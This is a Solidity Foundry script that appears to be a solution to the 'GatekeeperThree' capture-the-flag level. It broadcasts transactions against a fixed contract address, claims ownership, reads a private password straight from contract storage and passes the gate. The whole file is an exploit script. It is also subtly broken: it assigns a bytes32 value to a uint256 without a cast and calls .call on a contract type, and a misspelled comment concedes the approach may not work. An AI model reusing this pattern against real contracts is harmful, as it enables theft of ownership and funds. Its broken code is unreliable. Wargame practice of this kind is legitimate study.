// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {GatekeeperThree} from "z_levels/GatekeeperThree.sol";
import {Script} from "forge-std/Script.sol";
import {console} from "forge-std/console.sol";

contract GatekeeperThreeScript is Script{

    GatekeeperThree public gkt = GatekeeperThree(0x73379d8B82Fda494ee59555f333DF7D44483fD58);

    function run() external{

        vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
        gkt.construct0r();
        gkt.createTrick();
        uint256 password = vm.load(gkt.trick(),2);
        gkt.getAllowance(password);
        gkt.call{value:0.001 ether}(""); // If the send() from contract does not revert with false tyen create a Attack contarct instead.
        gkt.enter();
        vm.stopBroadcast();
    }
}
